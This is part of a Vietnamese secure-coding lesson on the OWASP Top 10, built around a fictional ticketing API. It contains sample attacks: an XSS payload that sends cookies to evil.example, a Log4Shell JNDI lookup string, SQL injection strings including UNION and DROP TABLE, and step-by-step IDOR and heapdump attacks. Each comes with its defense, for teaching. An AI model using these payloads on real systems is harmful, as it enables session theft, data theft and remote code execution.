# G8.01 — OWASP Top 10

| | |
|---|---|
| **Mức** | 🟡 Cần ở mốc sau (M7) |
| **Thời lượng** | Đọc 75–90 phút · Luyện tập 2 giờ · Áp dụng M7: 1 buổi (checklist OWASP) |
| **Cần biết trước** | [G0.16 Mạng: HTTP, TLS](../gd0-nen-tang/16-mang-may-tinh.md) · [G4.01 REST API](../gd4-backend/01-rest-api.md) · [G4.04 SQL](../gd4-backend/04-sql.md) · bài lab xác thực Express bạn đã làm |
| **Dùng cho** | **M7**: checklist OWASP cho mọi endpoint, threat model ([G8.06](06-threat-modeling.md)) · nền cho [G8.02](02-authentication.md), [G8.03](03-authorization.md), [G8.05](05-bao-mat-api-supply-chain.md) |
| **Roadmap** | GĐ8 — "OWASP Top 10: injection, XSS, CSRF, SSRF, broken access control…" |

## Mục tiêu bài học

Học xong bài này, bạn **làm được**:

1. Kể đúng tên và thứ tự 10 nhóm rủi ro của **OWASP Top 10 bản 2021**, và nói được bản 2025 đổi gì.
2. Với mỗi nhóm, **dựng lại một kịch bản tấn công từng bước** nhắm vào TicketHub, chỉ ra request nào, dòng code nào gây ra lỗ hổng.
3. Giải thích **cơ chế bên trong** của các lỗi kinh điển: vì sao câu SQL tham số hóa không bị injection, vì sao Log4Shell chạy được code từ xa, vì sao SSRF lấy được credential của cloud.
4. Chọn **phòng thủ đúng tầng** (code, cấu hình, hạ tầng, quy trình) cho từng nhóm, và nói được giá phải trả.
5. Viết được **test chứng minh** một lỗ hổng đã được vá (không chỉ "tôi đã sửa").
6. Lập **checklist OWASP cho một endpoint** của TicketHub, đầu ra bắt buộc của M7.

## Bản đồ bài học

```
 1. Bài toán ──► 2. Tư duy nền ──► 3. OWASP Top 10 là gì, đọc thế nào
                                            │
        ┌───────────────────────────────────┘
        ▼
 4. A01 Access Control ─► 5. A02 Crypto ─► 6. A03 Injection ─► 7. A04 Insecure Design
        │
        ▼
 8. A05 Misconfig ─► 9. A06 Components ─► 10. A07 AuthN ─► 11. A08 Integrity
        │
        ▼
 12. A09 Logging ─► 13. A10 SSRF ─► 14. Xử lý lỗi và header an toàn ─► 15. Công cụ
                                                                         │
 20. Ôn tập ◄── 19. Phỏng vấn ◄── 18. Sai lầm ◄── 17. Áp dụng M7 ◄── 16. Luyện tập
```

---

## 1. Bài toán: TicketHub lên Internet

### 1.1. Tình huống

Ở M0, TicketHub là một chương trình CLI chạy trên máy bạn. Người duy nhất gõ lệnh là bạn. Không ai "tấn công" một chương trình chỉ mình bạn dùng.

Tới M3, TicketHub có REST API. Tới M5, nó chạy trên staging ngoài cloud. Tới M7, nó nhận tiền thật qua webhook thanh toán. Từ lúc có một địa chỉ IP công khai, **bạn không còn chọn được ai gửi request tới mình nữa**.

Một buổi tối, Rock Night mở bán. Trong log có những request này:

```
GET  /bookings/B-123                    Authorization: Bearer <token của u77>   → 200
GET  /bookings/B-124                    Authorization: Bearer <token của u77>   → 200   ← ?!
GET  /bookings/B-125                    Authorization: Bearer <token của u77>   → 200
...  (40.000 request trong 10 phút, mỗi lần tăng số booking thêm 1)
GET  /events?sort=name;DROP TABLE holds                                          → 500
POST /webhooks/payment   {"bookingId":"B-901","status":"PAID"}  (không có chữ ký) → 200
```

Khách `u77` vừa đọc được booking của 40.000 người khác (họ tên, số vé, số tiền). Ai đó thử chèn SQL vào tham số `sort`. Ai đó gửi một webhook "đã thanh toán" giả, và nhận vé miễn phí.

Không có dòng nào ở trên dùng kỹ thuật cao siêu. Cả ba đều là **lỗi lập trình bình thường**: quên kiểm tra quyền, nối chuỗi SQL, tin dữ liệu từ bên ngoài.

### 1.2. Thử ba cách "ngây thơ"

**Cách A: "Hệ thống nhỏ, chẳng ai thèm tấn công."**

Sai vì kẻ tấn công không chọn bạn bằng tay. Các bot quét toàn bộ dải IPv4 liên tục để tìm `/actuator/heapdump`, `/.env`, `/.git/config`, trang đăng nhập admin mặc định. Một server mới mở cổng ra Internet thường bắt đầu nhận request dò quét rất sớm. Bạn không cần là mục tiêu; bạn chỉ cần **trùng một mẫu** mà bot đang tìm.

**Cách B: "Dùng framework lớn (Spring) là an toàn rồi."**

Spring Security cho bạn **công cụ** (xác minh JWT, chống CSRF, header an toàn), không cho bạn **chính sách**. Nó không biết booking B-124 thuộc về ai. Nó không cấm bạn nối chuỗi SQL. Nó không biết một khách giữ 500 ghế là bất thường. Lỗi số 1 của danh sách OWASP (A01) nằm đúng ở phần framework không làm hộ.

**Cách C: "Làm xong tính năng rồi cuối dự án quét bảo mật một lần."**

Một số lỗi là lỗi **thiết kế** (A04): không giới hạn số ghế mỗi lượt giữ, webhook không ký. Quét cuối dự án tìm ra chúng thì phải sửa lại cả luồng nghiệp vụ, đổi API, viết lại test. Chi phí sửa tăng theo thời gian lỗi tồn tại.

### 1.3. Ý tưởng then chốt

Bảo mật không phải một tính năng làm thêm ở cuối. Nó là **một câu hỏi bạn đặt cho mọi dòng code nhận dữ liệu từ bên ngoài**: "nếu người gửi là kẻ xấu thì sao?".

OWASP Top 10 là danh sách **10 câu trả lời phổ biến nhất** cho câu hỏi đó, rút ra từ dữ liệu thật. Bài này đi qua từng câu, mỗi câu bằng một vụ tấn công cụ thể vào TicketHub.

---

## 2. Tư duy nền: bốn nguyên tắc dùng cho cả 10 nhóm

### 2.1. Ví dụ đời thường: tòa nhà văn phòng

Hình dung một tòa nhà văn phòng:

```
  Đường phố (Internet)
        │
  ┌─────▼───────────────────────────────────────────────┐
  │ Cổng: bảo vệ kiểm tra thẻ nhân viên   (xác thực)    │  ← ranh giới tin cậy
  │   │                                                  │
  │   ├── Tầng 3, phòng Kế toán: khóa riêng (phân quyền) │
  │   ├── Tầng 5, phòng Server: khóa + sổ ký (log)       │
  │   └── Camera mọi hành lang               (giám sát)  │
  └──────────────────────────────────────────────────────┘
```

- Có thẻ qua cổng không có nghĩa là vào được phòng Kế toán. **Mỗi lớp kiểm tra một việc**, và một lớp hỏng thì lớp khác vẫn còn.
- Phòng mới xây xong mà chưa lắp khóa thì **mặc định đóng**, không phải mặc định mở.
- Nhân viên dọn dẹp có chìa khóa phòng họp, **không** có chìa phòng Server.
- Camera không ngăn được trộm, nhưng giúp **biết** đã có trộm và trộm làm gì.

### 2.2. Bốn nguyên tắc

| Nguyên tắc | Ý nghĩa | Trong TicketHub |
|---|---|---|
| **Không tin dữ liệu đầu vào** (never trust input) | Mọi thứ đi qua **ranh giới tin cậy** (trust boundary) đều có thể bị giả: body, query, header, cookie, file, webhook, cả token (cho tới khi đã xác minh chữ ký) | `customerId` lấy từ token đã xác minh, không từ body |
| **Phòng thủ nhiều lớp** (defense in depth) | Không dựa vào một lớp duy nhất | Kiểm tra quyền ở use case **và** truy vấn lọc theo `customer_id` |
| **Mặc định từ chối** (deny by default) | Không có luật nào khớp thì chặn | Endpoint mới chưa cấu hình quyền thì trả 401/403, không mở toang |
| **Quyền tối thiểu** (least privilege) | Mỗi người, mỗi service chỉ có đúng quyền cần thiết | DB user của app không có quyền `DROP TABLE` |

Thêm một nguyên tắc thứ năm hay bị quên: **thất bại an toàn** (fail securely). Khi có lỗi bất ngờ (không gọi được Keycloak, không đọc được khóa), hệ thống phải **từ chối** chứ không được "cho qua cho chắc".

```java
// ❌ Thất bại mở: lỗi khi kiểm tra quyền thì coi như có quyền
boolean allowed;
try {
  allowed = policy.canCancel(caller, booking);
} catch (RuntimeException e) {
  allowed = true;                 // "đừng để khách bị chặn oan"
}

// ✅ Thất bại đóng: không chắc thì từ chối, và ghi log để điều tra
boolean allowed;
try {
  allowed = policy.canCancel(caller, booking);
} catch (RuntimeException e) {
  log.error("Lỗi khi kiểm tra quyền hủy booking {}", booking.id(), e);
  allowed = false;
}
```

### 2.3. Ranh giới tin cậy của TicketHub ở M7

```
 Trình duyệt / app khách ──HTTPS──┐
 Cổng thanh toán (webhook) ──HTTPS─┤      ┌──────────── vùng tin cậy ─────────────────┐
 Kẻ tấn công ──────────HTTPS──────┤      │                                           │
                                  ▼      │                                           │
                       ┌──────────────────┐   ┌───────────┐   ┌──────────┐          │
                       │ TicketHub API    │──►│ PostgreSQL│   │  Redis   │          │
                       │ (Spring Boot)    │──►└───────────┘   └──────────┘          │
                       └──────────────────┘──► Keycloak (cấp và ký token)           │
                                  │                                                 │
                                  └──► URL bên ngoài (ảnh poster sự kiện) ◄── chú ý SSRF
                                         └───────────────────────────────────────────┘
```

Mọi mũi tên **đi vào** API từ bên trái là dữ liệu không tin cậy. Mũi tên **đi ra** từ API tới URL do người dùng cung cấp cũng nguy hiểm (mục 13).

> ✅ **Tự kiểm tra 2:** Header `X-Forwarded-For` (địa chỉ IP gốc của client do proxy thêm vào) có tin được không?
> <details><summary>Đáp án</summary>Chỉ tin được khi nó do <b>reverse proxy của chính bạn</b> thêm vào, và proxy đó ghi đè giá trị client tự gửi. Nếu API nhận request trực tiếp từ Internet, kẻ tấn công tự đặt <code>X-Forwarded-For: 1.2.3.4</code> để né rate limit theo IP. Đây là một ví dụ "header cũng là đầu vào không tin cậy".</details>

---

## 3. OWASP Top 10 là gì, đọc thế nào cho đúng

### 3.1. Định nghĩa

**OWASP** (Open Worldwide Application Security Project) là một tổ chức phi lợi nhuận về bảo mật ứng dụng. **OWASP Top 10** là tài liệu xếp hạng 10 **nhóm rủi ro** phổ biến và nguy hiểm nhất của ứng dụng web. Mỗi nhóm gom nhiều **CWE** (Common Weakness Enumeration: danh mục chuẩn các loại điểm yếu phần mềm, ví dụ CWE-89 là SQL injection).

Bản **2021** được xếp từ hai nguồn: dữ liệu kiểm thử do các tổ chức đóng góp (8 nhóm), và khảo sát cộng đồng chuyên gia (2 nhóm, cho những rủi ro mới mà dữ liệu kiểm thử chưa bắt kịp).

### 3.2. Danh sách bản 2021

| Mã | Tên chính thức | Một câu |
|---|---|---|
| **A01:2021** | Broken Access Control | Làm được việc không được phép |
| **A02:2021** | Cryptographic Failures | Dữ liệu nhạy cảm không được mật mã bảo vệ đúng |
| **A03:2021** | Injection | Dữ liệu bị hiểu thành lệnh (SQL, OS, LDAP, **XSS**) |
| **A04:2021** | Insecure Design | Lỗi nằm trong thiết kế, code đúng cũng không cứu |
| **A05:2021** | Security Misconfiguration | Cấu hình sai hoặc để mặc định (gồm cả XXE) |
| **A06:2021** | Vulnerable and Outdated Components | Thư viện có lỗ hổng đã biết |
| **A07:2021** | Identification and Authentication Failures | Xác thực yếu |
| **A08:2021** | Software and Data Integrity Failures | Tin code/dữ liệu chưa xác minh (gồm deserialization) |
| **A09:2021** | Security Logging and Monitoring Failures | Bị tấn công mà không biết |
| **A10:2021** | Server-Side Request Forgery (SSRF) | Server bị lừa gọi tới địa chỉ do kẻ tấn công chọn |

Mẹo nhớ thứ tự: "**A**ccess, **C**rypto, **I**njection, **D**esign, **M**isconfig, **C**omponents, **A**uthN, **I**ntegrity, **L**ogging, **S**SRF".

So với bản 2017: Broken Access Control nhảy từ hạng 5 lên **hạng 1** (theo OWASP, 94% ứng dụng được kiểm thử có ít nhất một dạng lỗi kiểm soát truy cập). XSS bị gộp vào Injection. Insecure Design, Software and Data Integrity Failures và SSRF là ba nhóm mới.

### 3.3. Bản 2025

Sau bản 2021, OWASP đã công bố **bản 2025** (xem top10.owasp.org). Thứ tự mới:

| 2025 | Tên | So với 2021 |
|---|---|---|
| A01 | Broken Access Control | Giữ hạng 1 (SSRF được gộp vào đây) |
| A02 | Security Misconfiguration | Từ hạng 5 lên |
| A03 | Software Supply Chain Failures | Mở rộng từ A06:2021 (cả chuỗi cung ứng, không chỉ thư viện cũ) |
| A04 | Cryptographic Failures | Từ hạng 2 xuống |
| A05 | Injection | Từ hạng 3 xuống |
| A06 | Insecure Design | Từ hạng 4 xuống |
| A07 | Authentication Failures | Đổi tên ngắn hơn |
| A08 | Software or Data Integrity Failures | Gần như giữ nguyên |
| A09 | Security Logging and Alerting Failures | Nhấn mạnh "cảnh báo" thay vì chỉ "giám sát" |
| A10 | Mishandling of Exceptional Conditions | **Mới**: xử lý lỗi sai, thất bại mở (mục 2.2) |

Bài này đi theo **bản 2021** vì nó là bản được trích dẫn rộng rãi trong tài liệu, công cụ và câu hỏi phỏng vấn. Tinh thần hai bản giống nhau. Khi làm checklist M7, ghi rõ bạn dùng bản nào.

### 3.4. Ba cách đọc sai

1. **"Top 10 là checklist đầy đủ."** Không. Nó là tài liệu **nâng nhận thức**. Muốn checklist kiểm tra chi tiết thì dùng **OWASP ASVS** (Application Security Verification Standard), có hàng trăm yêu cầu chia theo mức.
2. **"Hạng 1 nguy hiểm hơn hạng 10."** Không hẳn. Thứ hạng phản ánh **mức phổ biến** kết hợp tác động trong dữ liệu. Một lỗ SSRF duy nhất có thể làm lộ toàn bộ credential cloud.
3. **"Đây là danh sách cho API."** OWASP có danh sách riêng cho API: **OWASP API Security Top 10 (2023)**, đứng đầu là *API1 Broken Object Level Authorization* (BOLA, chính là IDOR bạn đã làm trong lab). TicketHub là một API nên nên đọc cả hai ([G8.05](05-bao-mat-api-supply-chain.md)).

---

## 4. A01 — Broken Access Control

### 4.1. Kịch bản tấn công từng bước

Đây là vụ ở mục 1.1, đi chậm từng bước:

```
Bước 1. u77 đặt vé Rock Night, nhận booking B-123. Mở DevTools, thấy:
        GET /bookings/B-123  → 200 {"id":"B-123","customer":"u77","seats":["A1","A2"],...}

Bước 2. Đổi tay thành B-124:
        GET /bookings/B-124  → 200 {"id":"B-124","customer":"u78",...}     ← lỗ hổng

Bước 3. Viết script lặp B-000000 → B-999999. Mã booking tăng dần nên dò rất dễ.

Bước 4. Thử tiếp với các hành động khác:
        POST /bookings/B-124/cancel        → 204   ← hủy vé của người khác
        POST /events (role CUSTOMER)       → 201   ← khách tạo được sự kiện
```

Code gây ra lỗ hổng trông rất "bình thường":

```java
// Trích đoạn controller, minh họa lỗi (chưa chạy)
@GetMapping("/bookings/{id}")
BookingResponse get(@PathVariable String id) {
  return bookings.findById(new BookingId(id))          // chỉ hỏi "có tồn tại không?"
      .map(BookingResponse::from)
      .orElseThrow(() -> new NotFoundException(id));   // quên hỏi "có phải của người gọi không?"
}
```

### 4.2. Vì sao lỗi này phổ biến nhất?

- Xác thực (bạn là ai) chỉ cần làm **một lần**, ở một filter chung. Phân quyền (bạn được làm gì với **cái này**) phải làm **ở mọi endpoint**, vì mỗi endpoint có luật riêng. Một trăm endpoint là một trăm cơ hội để quên.
- Test thông thường chỉ test "chủ nhân làm được". Hiếm ai viết test "người khác **không** làm được".
- Lỗi không gây crash, không có exception, log nhìn hoàn toàn bình thường: 200 OK.

Các dạng của A01:

| Dạng | Ví dụ TicketHub |
|---|---|
| **IDOR / BOLA** (đối tượng) | Xem, hủy booking của người khác bằng cách đổi ID |
| **Thiếu kiểm tra theo chức năng** (function level) | Khách gọi được `POST /events`, `GET /admin/reports` |
| **Leo thang quyền qua dữ liệu** (mass assignment) | `PATCH /me` với body `{"role":"ADMIN"}` được bind thẳng vào entity |
| **Sửa token/cookie** | Đổi claim `roles` trong JWT mà server không kiểm tra chữ ký |
| **CORS sai** | API cho mọi origin gửi request kèm cookie |
| **Duyệt cưỡng bức** (forced browsing) | Đoán URL `/internal/export.csv` không có bảo vệ |

### 4.3. Phòng thủ

1. **Kiểm tra quyền trên từng đối tượng, ở server, ở tầng use case.** Tải booking theo **cả** ID **và** chủ sở hữu. Không khớp thì trả **404**, để không xác nhận booking đó tồn tại.
2. **Mặc định từ chối**: luật cuối cùng của cấu hình là `anyRequest().authenticated()` hoặc `denyAll()`.
3. **`customerId` luôn lấy từ token đã xác minh**, không bao giờ từ path, query hay body.
4. **DTO riêng cho đầu vào** (không bind body vào entity) để chặn mass assignment.
5. **ID khó đoán** (UUID ngẫu nhiên) giúp **giảm** dò quét, nhưng **không thay** kiểm tra quyền. ID chỉ là tên, không phải chìa khóa.

Chi tiết cách làm ở [G8.03 Phân quyền](03-authorization.md).

### 4.4. Test chứng minh đã vá

| Given | When | Then |
|---|---|---|
| B-124 thuộc u78 | u77 gọi `GET /bookings/B-124` | **404**, body không chứa gì của u78 |
| B-124 thuộc u78 | u77 gọi `POST /bookings/B-124/cancel` | 404, B-124 vẫn `CONFIRMED` |
| u77 có role `CUSTOMER` | `POST /events` | 403 |
| Không có token | `GET /bookings/B-123` | 401 |

---

## 5. A02 — Cryptographic Failures

### 5.1. Kịch bản

Trước đây nhóm này tên là *Sensitive Data Exposure* (lộ dữ liệu nhạy cảm). Bản 2021 đổi tên để chỉ vào **nguyên nhân gốc**: mật mã bị thiếu hoặc dùng sai.

```
Kịch bản 1: Staging chạy HTTP thường. Khách ngồi quán cà phê, Wi-Fi công cộng.
            Kẻ cùng mạng bắt gói tin, đọc được: Authorization: Bearer eyJ...
            → dùng token đó gọi API thay khách cho tới khi token hết hạn.

Kịch bản 2: Bảng users lưu password = MD5(password). Một bản backup bị lộ.
            Kẻ tấn công tra bảng MD5 dựng sẵn → phần lớn mật khẩu phổ biến lộ ngay.
            Vì người dùng dùng lại mật khẩu, tài khoản email của họ cũng bị chiếm.

Kịch bản 3: Đưa email và số điện thoại vào payload JWT "cho tiện".
            JWT chỉ được KÝ, không được MÃ HÓA. Ai cầm token cũng đọc được.
```

### 5.2. Bên trong: bốn thứ hay bị nhầm

| | Đảo ngược được? | Cần khóa? | Dùng cho |
|---|---|---|---|
| **Encoding** (Base64, base64url) | Có, ai cũng làm được | Không | Định dạng. **Không phải bảo mật** |
| **Hash** (SHA-256, bcrypt, Argon2) | Không | Không | Toàn vẹn, lưu mật khẩu |
| **Mã hóa** (AES-GCM, TLS) | Có, nếu có khóa | Có | Bảo vệ dữ liệu cần đọc lại |
| **Chữ ký / MAC** (HMAC, RS256) | Không áp dụng | Có | Chứng minh **không bị sửa** và **ai** tạo ra |

Bạn đã thấy điều này trong lab: phần giữa của JWT chỉ là base64url, decode ra JSON ngay. Chữ ký (con dấu trên vé xem phim) chỉ chứng minh vé không bị sửa, **không che** nội dung vé.

### 5.3. Phòng thủ

- **TLS ở mọi nơi**, kể cả staging và kết nối tới DB nếu đi qua mạng dùng chung. Bật **HSTS** (`Strict-Transport-Security`) để trình duyệt không bao giờ thử HTTP.
- **Mật khẩu**: hash **chậm, có salt** (Argon2id hoặc bcrypt). Chi tiết [G8.02](02-authentication.md) và [G8.04](04-ma-hoa-secret.md).
- **Không lưu thứ không cần.** TicketHub **không lưu số thẻ**: cổng thanh toán giữ thẻ, ta chỉ giữ mã giao dịch. Ít dữ liệu nhạy cảm thì ít thứ để lộ, và phạm vi tuân thủ PCI DSS (chuẩn bảo mật dữ liệu thẻ) cũng nhỏ đi.
- **Không tự chế thuật toán**, dùng thư viện chuẩn (JCA, Spring Security Crypto). Dùng `SecureRandom`, không dùng `Random` hay `Math.random()` để sinh token.
- **Không đưa dữ liệu cá nhân vào JWT.** Token chỉ cần `sub` (mã khách) và quyền.

---

## 6. A03 — Injection

### 6.1. Kịch bản SQL injection từng bước

Endpoint tìm sự kiện theo tên, viết bằng `JdbcTemplate` với nối chuỗi:

```java
// ❌ Trích đoạn minh họa lỗi
String sql = "SELECT * FROM events WHERE name = '" + name + "'";
return jdbc.query(sql, mapper);
```

Kẻ tấn công gửi `GET /events/search?name=x' OR '1'='1`. Chuỗi SQL được dựng ra là (đã chạy thử bằng Java để in ra):

```
SELECT * FROM events WHERE name = 'x' OR '1'='1'
```

Đi từng bước xem DB "đọc" câu này thế nào:

```
Bước 1: Dấu ' sau chữ x ĐÓNG chuỗi mà lập trình viên đã mở.
Bước 2: Phần còn lại "OR '1'='1" trở thành CÚ PHÁP SQL, không còn là dữ liệu.
Bước 3: Điều kiện WHERE luôn đúng → trả về mọi sự kiện, kể cả sự kiện nháp chưa công bố.
Bước 4: Thay bằng x' UNION SELECT email, password_hash, ... FROM users --
        → bảng users bị đọc qua chính endpoint tìm sự kiện.
```

Bản chất: **dữ liệu và lệnh đi chung một kênh** (một chuỗi), và kẻ tấn công điều khiển được ranh giới giữa chúng.

### 6.2. Bên trong: vì sao câu tham số hóa an toàn?

```java
// ✅ Tham số hóa
jdbc.query("SELECT * FROM events WHERE name = ?", mapper, name);
```

Với PostgreSQL, driver JDBC gửi câu lệnh theo **giao thức truy vấn mở rộng** (extended query protocol), tách thành các thông điệp riêng:

```
Parse   : "SELECT * FROM events WHERE name = $1"   ← DB phân tích cú pháp, CHƯA có dữ liệu
Bind    : $1 = "x' OR '1'='1"                       ← dữ liệu gửi riêng, đã biết là một giá trị
Execute
```

Lúc DB phân tích cú pháp, dữ liệu **chưa tồn tại**. Khi dữ liệu tới, nó được gắn vào một chỗ đã định là "một giá trị chuỗi". Không có cách nào để giá trị đó đổi được cấu trúc câu lệnh. Kết quả: tìm sự kiện có tên đúng bằng chuỗi `x' OR '1'='1`, tức không có kết quả nào.

So với "escape dấu nháy bằng tay": bạn phải nhớ escape ở **mọi** chỗ, đúng với **từng** hệ quản trị CSDL, **từng** bảng mã. Chỉ cần quên một chỗ. Tham số hóa thì an toàn theo cấu trúc, không phụ thuộc việc bạn nhớ.

### 6.3. Chỗ tham số hóa không giúp được

Tham số chỉ thay được **giá trị**, không thay được **tên cột, tên bảng, từ khóa** như `ASC`/`DESC`. Đây là chỗ hay bị lọt:

```java
// GET /events?sort=name   → người dùng chọn cột sắp xếp
// ❌ "ORDER BY " + sort   → sort = "name;DROP TABLE holds" (dòng log ở mục 1.1)

// ✅ Danh sách cho phép (allowlist): ánh xạ từ giá trị người dùng sang tên cột CỐ ĐỊNH
private static final Map<String, String> SORT_COLUMNS = Map.of(
    "name", "name",
    "date", "starts_at",
    "price", "min_price");

String column = SORT_COLUMNS.get(sort);
if (column == null) {
  throw new InvalidInputException("Không sắp xếp được theo: " + sort);
}
String sql = "SELECT * FROM events ORDER BY " + column;   // column là hằng số của ta, không phải của người dùng
```

Cũng nhớ: **JPQL/HQL nối chuỗi cũng bị injection**. `@Query` của Spring Data với tham số `:name` thì an toàn; `entityManager.createQuery("... WHERE e.name = '" + name + "'")` thì không.

### 6.4. XSS: injection vào trang HTML

**XSS** (Cross-Site Scripting) là injection mà "trình thông dịch" bị lừa là **trình duyệt**. Bản 2021 gộp XSS vào A03.

Kịch bản: organizer nhập mô tả sự kiện:

```html
Đêm nhạc rock lớn nhất năm! <img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">
```

Trang chi tiết sự kiện in mô tả ra HTML **không escape**. Mọi khách mở trang đều chạy đoạn script đó. Nếu token nằm trong `localStorage` hoặc cookie không có `HttpOnly`, nó bị gửi đi.

Phòng thủ nhiều lớp:

| Lớp | Cách |
|---|---|
| Đầu ra | **Escape theo ngữ cảnh** khi in ra HTML. Template engine làm sẵn: Thymeleaf `th:text` escape, `th:utext` thì **không**. React escape mặc định, trừ `dangerouslySetInnerHTML` |
| Dữ liệu giàu định dạng | Nếu thật sự cho phép HTML, lọc bằng thư viện sanitizer với allowlist thẻ (ví dụ OWASP Java HTML Sanitizer) |
| Trình duyệt | Header **Content-Security-Policy** chặn script inline và script từ domain lạ |
| Cookie | `HttpOnly` để JavaScript không đọc được cookie phiên |

Nguyên tắc: **escape lúc in ra (output), không phải lúc nhận vào (input)**. Lý do: lúc nhận vào bạn chưa biết dữ liệu sẽ được in ở đâu (HTML, thuộc tính HTML, JavaScript, URL, CSV), mỗi nơi cần cách escape khác nhau.

### 6.5. Các họ injection khác

| Họ | Trình thông dịch bị lừa | Phòng |
|---|---|---|
| OS command | Shell (`sh -c "convert " + file`) | `ProcessBuilder` với từng tham số riêng, không qua shell; allowlist |
| LDAP | Máy chủ thư mục | Escape bằng thư viện chuẩn |
| Expression (SpEL, OGNL) | Bộ đánh giá biểu thức | Không bao giờ đánh giá biểu thức lấy từ người dùng |
| Log injection | Người đọc log, công cụ phân tích log | Log có cấu trúc (JSON), không cho xuống dòng trong giá trị ([G7.01](../gd7-giam-sat/01-logging.md)) |

> ✅ **Tự kiểm tra 6:** Một bạn nói "tôi đã validate `name` chỉ gồm chữ cái và khoảng trắng, nên nối chuỗi cũng được". Đúng không?
> <details><summary>Đáp án</summary>Hôm nay đúng, nhưng an toàn đó phụ thuộc vào <b>một quy tắc ở chỗ khác</b>. Sáu tháng sau ai đó nới validation để cho phép tên có dấu nháy ("Rock 'n' Roll Night"), và lỗ hổng mở lại mà không ai nhận ra. Validate đầu vào là một lớp tốt (defense in depth), nhưng không thay được tham số hóa.</details>

---

## 7. A04 — Insecure Design

### 7.1. Kịch bản: bot giữ ghế

Không có dòng code nào sai. Mọi endpoint kiểm tra quyền đúng, truy vấn tham số hóa. Nhưng:

```
20:00:00  Rock Night mở bán, 2.000 ghế.
20:00:01  Bot với 50 tài khoản, mỗi tài khoản gọi POST /holds giữ 40 ghế.
20:00:02  50 × 40 = 2.000 ghế đều HELD. Người mua thật thấy "Hết chỗ".
20:10:02  Hết TTL, ghế được nhả. Bot giữ lại ngay trong 1 giây.
          Lặp lại suốt đêm. Bot bán "suất mua" cho phe vé.
```

Đây là **lỗi thiết kế**: luật nghiệp vụ không tính tới người dùng có ý đồ xấu. Code đúng 100% theo đặc tả, nhưng đặc tả thiếu.

### 7.2. Phân biệt với lỗi cài đặt

| | Lỗi cài đặt (implementation) | Lỗi thiết kế (design) |
|---|---|---|
| Ví dụ | Quên kiểm tra chủ booking | Không có giới hạn ghế mỗi lượt giữ |
| Cách sửa | Sửa vài dòng code | Đổi luật nghiệp vụ, API, có khi cả UX |
| Ai bắt được | Code review, SAST, test | Threat modeling **trước khi code** |

### 7.3. Phòng thủ

- **Threat modeling** (mô hình hóa mối đe dọa) cho mỗi tính năng mới: "kẻ xấu sẽ lạm dụng tính năng này thế nào?" ([G8.06](06-threat-modeling.md)).
- **Giới hạn nghiệp vụ** ghi thẳng vào domain: tối đa 8 ghế mỗi lượt giữ, tối đa 1 lượt giữ đang hoạt động mỗi khách mỗi sự kiện, tối đa N vé mỗi khách mỗi sự kiện.
- **Rate limit** theo khách và theo IP cho `POST /holds` (M7, [G9.04](../gd9-system-design/04-rate-limiting-resilience.md)).
- **Abuse case** song song với use case: viết "là kẻ phe vé, tôi muốn giữ hết ghế để..." rồi thiết kế chặn.
- Dùng các mẫu thiết kế đã được kiểm chứng (OIDC, thư viện xác thực) thay vì tự chế.

Giá phải trả: giới hạn quá chặt làm phiền khách thật (gia đình 10 người muốn ngồi cạnh nhau). Đây là quyết định sản phẩm, cần ghi vào ADR cùng lý do.

---

## 8. A05 — Security Misconfiguration

### 8.1. Kịch bản: Actuator mở ra Internet

Spring Boot Actuator có endpoint `/actuator/heapdump`: tải về **toàn bộ bộ nhớ heap** của JVM. Trong heap có mọi thứ app đang giữ: mật khẩu DB đã đọc từ biến môi trường, secret ký webhook, token của khách vừa gửi request.

```
Bước 1. Bot quét thấy https://staging.tickethub.example/actuator trả 200.
Bước 2. GET /actuator/heapdump → file vài trăm MB.
Bước 3. Mở bằng công cụ phân tích heap, tìm chuỗi "jdbc:postgresql" và "password".
Bước 4. Có mật khẩu DB. Nếu DB lại mở cổng ra Internet: đọc toàn bộ dữ liệu.
```

Nguyên nhân: ai đó thêm `management.endpoints.web.exposure.include=*` để "debug cho nhanh" rồi quên xóa. Các bản Spring Boot gần đây mặc định chỉ mở `health` qua HTTP. Cấu hình sai đến từ việc **chủ động mở rộng** rồi quên.

### 8.2. Các dạng hay gặp

| Dạng | Ví dụ |
|---|---|
| Tài khoản mặc định | Keycloak admin `admin/admin` trên staging |
| Lộ chi tiết lỗi | Stack trace, tên bảng, phiên bản thư viện trong response 500 |
| Tính năng thừa | Actuator, Swagger UI, H2 console bật ở production |
| CORS quá rộng | Phản chiếu mọi `Origin` kèm `Access-Control-Allow-Credentials: true` |
| Thiếu header an toàn | Không có HSTS, CSP |
| Quyền cloud | Bucket lưu poster sự kiện cho công khai **ghi** |
| XXE (XML External Entity) | Parser XML cho phép entity ngoài, đọc được file trên server. Bản 2021 xếp vào A05 |

### 8.3. Phòng thủ

- **Cấu hình theo môi trường, mặc định an toàn**: profile `prod` không bao giờ mở endpoint debug ([G6.03](../gd6-devops/03-moi-truong-12factor.md)).
- **Actuator** chạy trên cổng quản trị riêng, không đi qua load balancer công khai; chỉ mở `health`, `info`, `prometheus`.
- **Hạ tầng dưới dạng code** (Terraform) để cấu hình được review như code và không trôi dạt ([G6.05](../gd6-devops/05-kubernetes-terraform.md)).
- **Kiểm tra tự động**: test khởi động app với profile `prod` rồi khẳng định `/actuator/env` trả 404.
- Đổi mọi mật khẩu mặc định trước khi một máy chủ chạm Internet.

---

## 9. A06 — Vulnerable and Outdated Components

### 9.1. Câu chuyện có thật: Log4Shell (12/2021, CVE-2021-44228)

**CVE** (Common Vulnerabilities and Exposures) là mã định danh công khai của một lỗ hổng cụ thể. Log4Shell là lỗ hổng trong **Log4j 2**, thư viện log rất phổ biến của Java. Từng bước:

```
Bước 1. Ứng dụng log một giá trị do người dùng gửi, ví dụ User-Agent:
          log.info("Request từ {}", request.getHeader("User-Agent"));

Bước 2. Kẻ tấn công gửi User-Agent: ${jndi:ldap://evil.example/a}

Bước 3. Log4j bản lỗi có tính năng "lookup": thấy ${...} trong thông điệp log thì THAY THẾ nó.
        Lookup jndi: khiến JVM kết nối tới máy chủ LDAP của kẻ tấn công.

Bước 4. Máy chủ LDAP trả về tham chiếu tới một class Java từ xa.
        Tùy phiên bản JVM và cấu hình, class đó được tải và CHẠY trong server của bạn.

Bước 5. Kẻ tấn công có quyền chạy code trên server (RCE: remote code execution).
```

Điều đáng sợ: lập trình viên **không viết dòng nào sai**. Log một header là việc ai cũng làm. Lỗ hổng nằm trong thư viện, và thư viện đó nằm sâu trong cây phụ thuộc (dependency tree) của rất nhiều sản phẩm. Nhiều đội mất nhiều ngày chỉ để **trả lời được câu hỏi** "chúng ta có dùng Log4j không, ở đâu, bản nào?".

